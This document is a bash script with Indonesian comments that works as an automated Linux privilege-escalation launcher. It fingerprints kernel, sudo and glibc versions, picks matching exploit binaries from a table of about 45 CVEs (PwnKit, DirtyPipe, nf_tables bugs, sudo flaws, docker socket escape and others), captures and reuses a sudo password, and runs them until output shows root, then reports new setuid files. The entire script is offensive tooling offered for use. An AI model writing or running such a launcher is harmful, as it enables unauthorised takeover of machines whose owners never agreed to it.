#!/bin/bash
# =====================================================================
#  run.sh - kernel-aware LPE runner (menu, live output, tanpa log)
#  exploit di ./file/, dijalankan sesuai range kernel masing2
# ---------------------------------------------------------------------
#  ./run.sh            menu interaktif
#  ./run.sh --all      auto-run semua, tanpa menu
#  ./run.sh --dry      deteksi saja
#  ./run.sh --force    abaikan filter kernel
#  ./run.sh --no-tty   stdin /dev/null (tanpa prompt sudo)
#  Ctrl-C saat jalan: sekali = lewati, dua kali = batal
# =====================================================================

set -uo pipefail
cd -- "$(dirname -- "$(readlink -f -- "$0")")" || exit 1

TIMEOUT="${TIMEOUT:-180}"
AUTORUN=0; DRY=0; FORCE=0; TTY=1
[ -t 0 ] || TTY=0
for a in "$@"; do
    case "$a" in
        --all) AUTORUN=1 ;;
        --dry) DRY=1 ;;
        --force) FORCE=1 ;;
        --no-tty) TTY=0 ;;
        -h|--help) sed -n '2,11p' "$0"; exit 0 ;;
        *) echo "[!] opsi tak dikenal: $a"; exit 1 ;;
    esac
done

r=$'\e[31m'; g=$'\e[32m'; y=$'\e[33m'; b=$'\e[36m'; d=$'\e[2m'; z=$'\e[0m'

# exploit yang jalur serangnya butuh autentikasi sudo
NEEDPW=" sudo-chroot sudoedit sudo-pwfeedback glibc-outputcharset "
PWFILE=""

[ -d file ] || { echo "${r}[-] folder ./file tidak ada${z}"; exit 1; }

# SHELL harus valid, dipakai PwnKit
if [ -z "${SHELL:-}" ] || ! grep -qx "${SHELL:-/nonexistent}" /etc/shells 2>/dev/null; then
    SHELL="$(command -v bash || echo /bin/sh)"
    export SHELL
fi

KREL="$(uname -r)"
key() {
    local s="$1" mode="$2" ver rcpart rc=99999 maj min pat fill=0
    [ "$mode" = max ] && fill=9999
    s="${s#v}"; ver="${s%%-*}"
    [ "$s" != "${s%%-*}" ] && rcpart="${s#*-}" || rcpart=""
    [[ "$rcpart" =~ ^rc([0-9]+) ]] && rc="${BASH_REMATCH[1]}"
    maj="${ver%%.*}"; ver="${ver#*.}"
    min="${ver%%.*}"; ver="${ver#*.}"
    pat="${ver%%.*}"
    [[ "$maj" =~ ^[0-9]+$ ]] || maj=$fill
    [[ "$min" =~ ^[0-9]+$ ]] || min=$fill
    [[ "$pat" =~ ^[0-9]+$ ]] || pat=$fill
    printf '%04d%04d%04d%05d' "$maj" "$min" "$pat" "$rc"
}
KKEY="$(key "$KREL" max)"
in_range() { [ "$KKEY" -ge "$(key "$1" min)" ] && [ "$KKEY" -le "$(key "$2" max)" ]; }

glibc_ok() {
    local v maj min
    v=$(ldd --version 2>/dev/null); v=${v%%$'\n'*}; v=${v##* }
    maj=${v%%.*}; min=${v#*.}; min=${min%%.*}
    [ "$maj" = 2 ] && [ "$min" -ge "$1" ] && [ "$min" -le "$2" ]
}
sudo_v() { local v; v=$(sudo -V 2>/dev/null); v=${v%%$'\n'*}; printf '%s\n' "${v##* }"; }
sudo_below() { [ -n "$(sudo_v)" ] && [ "$(sudo_v)" != "$1" ] && printf '%s\n%s\n' "$(sudo_v)" "$1" | sort -V -C; }
sudo_ge() { ! sudo_below "$1"; }
sudo_in() { sudo_ge "$1" && sudo_below "$2"; }

IS_UBUNTU=0; grep -qi '^ID=ubuntu' /etc/os-release 2>/dev/null && IS_UBUNTU=1

echo "${b}=====================================================${z}"
echo " run.sh - kernel-aware LPE runner"
echo " kernel : $KREL   arch: $(uname -m)"
echo " user   : $(id -un) (uid=$(id -u))"
echo " stdin  : $([ "$TTY" -eq 1 ] && echo tty || echo null)"
echo "${b}=====================================================${z}"
echo

TABLE=(
"fuse-oob-static;FUSE OOB;CVE-2026-31694;6.15;9.x;command -v fusermount3 >/dev/null;"
"stackrot-static;StackRot;CVE-2023-3269;6.1;6.4;[ \"$(nproc)\" -ge 2 ] && grep -q '^processor' /proc/cpuinfo;"
"nft32233-static;nf_tables UAF (obj);CVE-2023-32233;5.1;6.3.3;lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1;"
"nft32250-static;nf_tables UAF (mqueue);CVE-2022-32250;5.13;5.18.1;command -v gcc >/dev/null && (lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1);"
"nft1015-static;nf_tables OOB;CVE-2022-1015;5.12;5.16;lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1;"
"needle-static;nf_tables stack OOB;CVE-2023-0179;5.5;6.2;lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1;"
"nfdup-static;nf_dup_netdev UAF;CVE-2022-25636;5.4;5.16.11;lsmod | grep -qE '^nf_dup' || modprobe -n nf_dup_netdev >/dev/null 2>&1;"
"fsctx-static;fs_context heap overflow;CVE-2022-0185;5.1;5.16.1;lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1;"
"watchq-static;watch_queue OOB;CVE-2022-0995;5.8;5.16.16;;;;"
"nft1086-static;nf_tables double-free;CVE-2024-1086;5.14;6.7;lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1;"
"nfrag-static;nf_tables type confusion;CVE-2022-34918;5.18;5.19;lsmod | grep -q '^nf_tables' || modprobe -n nf_tables >/dev/null 2>&1;"
"clsroute-static;cls_route UAF;CVE-2022-2588;5.12;5.19;lsmod | grep -q '^cls_route' || modprobe -n cls_route >/dev/null 2>&1;"
"overlayfs-static;overlayfs SUID copy;CVE-2023-0386;5.11;6.2;lsmod | grep -q '^overlay' || modprobe -n overlay >/dev/null 2>&1;"
"nft22555-static;netfilter OOB (32-bit);CVE-2021-22555;2.6.19;5.11;lsmod | grep -qE '^(ip6?_tables|xt_)' || modprobe -n ip_tables >/dev/null 2>&1;"
"sudo-chroot;Sudo chroot;CVE-2025-32463;0;999;sudo_in 1.9.14 1.9.18;id"
"baron-samedit-static;Baron Samedit;CVE-2021-3156;0;999;sudo_below 1.9.5p2;"
"looney-tunables-static;Looney Tunables;CVE-2023-4911;0;999;glibc_ok 34 38;"
"sudoedit;Sudoedit EDITOR;CVE-2023-22809;0;999;sudo_below 1.9.12p2;"
"sudo-pwfeedback;Sudo pwfeedback;CVE-2019-18634;0;999;grep -rqE '^[^#]*pwfeedback' /etc/sudoers /etc/sudoers.d/ 2>/dev/null;"
"dirty-sock;dirty_sock;CVE-2019-7304;0;999;test -S /run/snapd.socket && command -v python3 >/dev/null;"
"glibc-outputcharset;glibc OUTPUT_CHARSET;CVE-2026-136270;0;999;glibc_ok 0 44 && test -u /usr/bin/su;"
"zcopyreaper-static;ZcopyReaper;CVE-2026-43502;4.17;7.1-rc3;lsmod | grep -q '^rds' || modprobe -n rds >/dev/null 2>&1;"
"dirty-pedit-static;Dirty Pedit;CVE-2026-46331;5.18;7.1-rc7;;"
"packet-edit-meme-static;PACKET_EDIT_MEME;CVE-2026-46331;5.18;7.1;;@UBUNTU@"
"copyfail-go-static;CopyFail;CVE-2026-31431;5.0;7.x;;"
"dirtyfrag-static;DirtyFrag;CVE-2026-43284;0;999;;"
"fragnesia-static;Fragnesia;CVE-2026-46300;0;999;;"
"fragnesia2-static;Fragnesia v2;enhanced;0;999;;"
"skb-shift-static;skb_shift;CVE-2026-43503;3.9;7.1-rc5;;"
"gro-flag-loss-static;GRO Flag Loss;CVE-2026-43503;3.9;7.1-rc5;;"
"dirtyclone-static;DirtyClone;CVE-2026-43503;7.1-rc1;7.1-rc4;;"
"dirtydecrypt-static;DirtyDecrypt;CVE-2026-31635;5.0;7.x;;"
"pintheft-static;PinTheft;page-cache;5.0;7.x;;"
"pidfd-race-static;pidfd-race;CVE-2026-46333;5.0;7.x;;"
"cifswitch-static;CIFSwitch;CVE-2026-46243;5.0;7.x;test -x /usr/sbin/cifs.upcall || test -x /sbin/cifs.upcall;"
"ipv6-frag-escape-static;IPv6 Frag Escape;6.12.x escape;6.12.0;6.12.999;grep -qw la57 /proc/cpuinfo;"
"dirtypipe-static;DirtyPipe;CVE-2022-0847;5.8;5.16.11;;"
"nft-uaf2-static;nft UAF2;CVE-2022-2586;5.0;5.18;;"
"overlayfs-static;OverlayFS;CVE-2021-3493;3.0;5.11;;"
"netfilter-oob-static;netfilter OOB;CVE-2021-22555;2.6.32;5.11;;"
"bad-epoll-static;Bad Epoll;CVE-2026-46242;6.12.67;6.12.67;[ \"$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)\" = 0 ];"
"pwnkit-static;PwnKit;CVE-2021-4034;0;999;test -u /usr/bin/pkexec || test -u /sbin/pkexec;"
"polkit-dbus-static;Polkit D-Bus;CVE-2021-3560;0;999;command -v dbus-send >/dev/null && pgrep -x polkitd >/dev/null;"
"pack2theroot-static;Pack2TheRoot;CVE-2026-41651;0;999;command -v dbus-send >/dev/null;"
"docker-sock-static;Docker Socket;escape;0;999;test -w /var/run/docker.sock;"
)

table_rec() { local x; for x in "${TABLE[@]}"; do [ "${x%%;*}" = "$1" ] && { printf '%s' "$x"; return 0; }; done; return 1; }

PLAN=(); SKIPPED=(); TOT=0
for rec in "${TABLE[@]}"; do
    IFS=';' read -r bin name cve kmin kmax prereq extra <<<"$rec"
    if [ ! -f "file/$bin" ]; then SKIPPED+=("$name|tidak ada di ./file"); continue; fi
    if [ "$FORCE" -eq 0 ] && ! in_range "$kmin" "$kmax"; then SKIPPED+=("$name|di luar range $kmin-$kmax"); continue; fi
    met=1
    if [ -n "$prereq" ]; then eval "$prereq" >/dev/null 2>&1 || met=0; fi
    args=""
    case "$extra" in
        @UBUNTU@) [ "$IS_UBUNTU" -eq 1 ] && args="--ubuntu" ;;
        *) args="$extra" ;;
    esac
    pwmiss=0
    case "$NEEDPW" in *" $bin "*) [ -z "$PWFILE" ] && pwmiss=1 ;; esac
    TOT=$((TOT+1)); PLAN+=("$bin|$name|$args|$met|$pwmiss")
done

echo "${b}+----------------------${z}${g} Available ${z}${b}----------------------+${z}"
echo
for k in "${!PLAN[@]}"; do
    IFS='|' read -r bin name args met pwmiss <<<"${PLAN[$k]}"
    rec="$(table_rec "$bin")" || continue
    IFS=';' read -r _ _ cve kmin kmax prereq extra <<<"$rec"
    if [ "$kmin" = 0 ] && [ "$kmax" = 999 ]; then rng="${d}universal${z}"; else rng="${d}${kmin} - ${kmax}${z}"; fi
    tag=""
    [ "$met" -eq 0 ] && tag=" ${y}[!]${z}"
    [ "$pwmiss" -eq 1 ] && tag="$tag ${y}[butuh password]${z}"
    printf '%3d) %s%-22s%s %-16s %s%s\n' "$((k+1))" "$g" "$name" "$z" "$cve" "$rng" "$tag"
done

if [ "${#SKIPPED[@]}" -gt 0 ]; then
    echo
    printf '%s[*] dilewati (%d):%s\n' "$d" "${#SKIPPED[@]}" "$z"
    for sk in "${SKIPPED[@]}"; do printf '    %-22s %s\n' "${sk%%|*}" "${sk#*|}"; done
fi

echo
if [ "$TOT" -eq 0 ]; then echo "${r}[-] tidak ada exploit yang cocok untuk kernel $KREL${z}"; exit 1; fi
printf '%s[*] %d kandidat siap dijalankan%s   %s([!] = prasyarat belum terpenuhi)%s\n' "$g" "$TOT" "$z" "$d" "$z"
[ "$DRY" -eq 1 ] && exit 0

show_info() {
    local k bin name args met pwmiss rec cve kmin kmax prereq extra
    echo
    for k in "${!PLAN[@]}"; do
        IFS='|' read -r bin name args met pwmiss <<<"${PLAN[$k]}"
        rec="$(table_rec "$bin")" || continue
        IFS=';' read -r _ _ cve kmin kmax prereq extra <<<"$rec"
        printf ' %d) %s\n' "$((k+1))" "$name"
        printf '    binary : file/%s\n' "$bin"
        printf '    CVE    : %s\n' "$cve"
        if [ "$kmin" = 0 ] && [ "$kmax" = 999 ]; then printf '    kernel : universal\n'; else printf '    kernel : %s - %s\n' "$kmin" "$kmax"; fi
        printf '    syarat : %s\n' "${prereq:-tidak ada}"
        if [ "$met" -eq 1 ]; then printf '    status : %sterpenuhi%s\n' "$g" "$z"; else printf '    status : %sBELUM terpenuhi%s\n' "$y" "$z"; fi
        [ "$pwmiss" -eq 1 ] && printf '    auth   : %sbutuh password sudo%s\n' "$y" "$z"
        [ -n "$args" ] && printf '    args   : %s\n' "$args"
        echo
    done
}

SEL=()
if [ "$AUTORUN" -eq 1 ]; then
    SEL=("${PLAN[@]}")
else
    while :; do
        echo
        printf '%s[0]%s    Auto-run all viable exploits (recommended)\n' "$b" "$z"
        printf '%s[1-%d]%s Select specific exploit number\n' "$b" "$TOT" "$z"
        printf '%s[99]%s   Show detailed info about each exploit\n' "$b" "$z"
        printf '%s[00]%s   Quit\n\n' "$b" "$z"
        printf 'Your choice: '
        IFS= read -r choice || { echo; exit 0; }
        choice="${choice//[[:space:]]/}"
        case "$choice" in
            0) SEL=("${PLAN[@]}"); break ;;
            00|q|Q) echo "bye"; exit 0 ;;
            99) show_info; continue ;;
            ''|*[!0-9]*) echo "${r}[!] pilihan tidak valid${z}"; continue ;;
        esac
        if [ "$choice" -ge 1 ] && [ "$choice" -le "$TOT" ]; then SEL=("${PLAN[$((choice-1))]}"); break; fi
        echo "${r}[!] nomor di luar 1-$TOT${z}"
    done
fi

STOP=1
[ "${#SEL[@]}" -gt 1 ] && [ "$AUTORUN" -eq 0 ] && STOP=0
echo
printf '%s[*] %d exploit akan dijalankan%s   %s(Ctrl-C = lewati)%s\n' "$b" "${#SEL[@]}" "$z" "$d" "$z"

if [ "$TTY" -eq 1 ] && command -v sudo >/dev/null 2>&1 && ! sudo -n true 2>/dev/null; then
    printf '%s[sudo] password (kosongkan kalau tidak tahu): %s' "$d" "$z"
    read -rs PW; echo
    if [ -n "${PW:-}" ]; then
        PWFILE="$(mktemp)"; printf '%s\n' "$PW" >"$PWFILE"; chmod 600 "$PWFILE"
        trap 'rm -f "$PWFILE"' EXIT
        printf '%s\n' "$PW" | sudo -S -v 2>/dev/null
        # tandai ulang: password kini tersedia
        for i in "${!PLAN[@]}"; do
            IFS='|' read -r bin name args met pwmiss <<<"${PLAN[$i]}"
            case "$NEEDPW" in *" $bin "*) PLAN[$i]="$bin|$name|$args|$met|0" ;; esac
        done
    else
        printf '%s[*] tanpa password: exploit bersudo akan ditandai dan dilewati%s\n' "$y" "$z"
    fi
    unset PW
fi

BASE="$(find /tmp /var/tmp /dev/shm -maxdepth 2 -type f -perm -4000 2>/dev/null | sort)"
chmod +x file/* 2>/dev/null

HAVE_PTY=""; command -v script >/dev/null 2>&1 && HAVE_PTY=1
run_one() {
    cd file || return 1
    local PRE=""
    [ -n "$PWFILE" ] && PRE="sudo -S -v < '$PWFILE' 2>/dev/null; "
    if [ -n "$HAVE_PTY" ]; then
        script -q -e -f -c "${PRE}exec timeout --kill-after=10 $TIMEOUT ./$1 $2" "$3"
    else
        timeout --kill-after=10 "$TIMEOUT" "./$1" $2 > >(tee "$3") 2>&1
    fi
}

SKIPPING=0
on_int() {
    if [ "$SKIPPING" -eq 1 ]; then printf '\n%s[!] dibatalkan%s\n' "$y" "$z"; trap - INT; exit 130; fi
    SKIPPING=1
    printf '\n%s[!] dilewati, lanjut%s\n' "$y" "$z"
}
trap on_int INT

OK=(); FAIL=(); SKIP=(); n=0; tot=${#SEL[@]}
for p in "${SEL[@]}"; do
    IFS='|' read -r bin name args met pwmiss <<<"$p"
    n=$((n+1)); BUF="$(mktemp)"
    printf '\n%s[%d/%d] %s%s  %s(file/%s %s)%s\n' "$b" "$n" "$tot" "$name" "$z" "$d" "$bin" "${args:--}" "$z"
    if [ "$pwmiss" -eq 1 ] && [ "$tot" -gt 1 ]; then
        printf '%s-> dilewati (butuh password)%s\n' "$y" "$z"
        rm -f "$BUF"; SKIP+=("$name"); continue
    fi

    SKIPPING=0; T0=$SECONDS
    run_one "$bin" "$args" "$BUF"
    rc=$?
    EL=$((SECONDS-T0))

    if [ "$SKIPPING" -eq 1 ]; then
        printf '%s-> dilewati%s (%ss)\n' "$y" "$z" "$EL"
        rm -f "$BUF"; SKIP+=("$name"); SKIPPING=0
        continue
    fi

    if grep -qiE 'uid=0\(root\)|euid=0|root shell|you are root|now root|setuid.?root|\[.\]\s*root' "$BUF" 2>/dev/null; then
        printf '%s-> SUKSES%s (rc=%s, %ss)\n' "$g" "$z" "$rc" "$EL"
        OK+=("$name"); rm -f "$BUF"
        [ "$STOP" -eq 1 ] && { printf '\n%s[!] stop: root didapat.%s\n' "$g" "$z"; break; }
    elif [ "$rc" -eq 124 ] || [ "$rc" -eq 137 ]; then
        printf '%s-> TIMEOUT%s (%ss)\n' "$y" "$z" "$EL"
        FAIL+=("$name"); rm -f "$BUF"
    else
        #printf '%s-> gagal%s (rc=%s, %ss)\n' "$r" "$z" "$rc" "$EL"
        FAIL+=("$name"); rm -f "$BUF"
    fi
done
trap - INT

echo
echo "${b}================= RINGKASAN =================${z}"
printf ' kernel  : %s\n sukses  : %d   gagal: %d   lewat: %d\n' "$KREL" "${#OK[@]}" "${#FAIL[@]}" "${#SKIP[@]}"
[ "${#OK[@]}" -gt 0 ] && printf "${g} + %s${z}\n" "${OK[@]}"
[ "${#SKIP[@]}" -gt 0 ] && printf "${y} ~ %s${z}\n" "${SKIP[@]}"

echo
echo "[*] artefak setuid BARU:"
NEW="$(find /tmp /var/tmp /dev/shm -maxdepth 2 -type f -perm -4000 2>/dev/null | sort | comm -13 <(echo "$BASE") -)"
if [ -n "$NEW" ]; then echo "$NEW" | while read -r s; do ls -l -- "$s"; done; else echo "  (tidak ada)"; fi
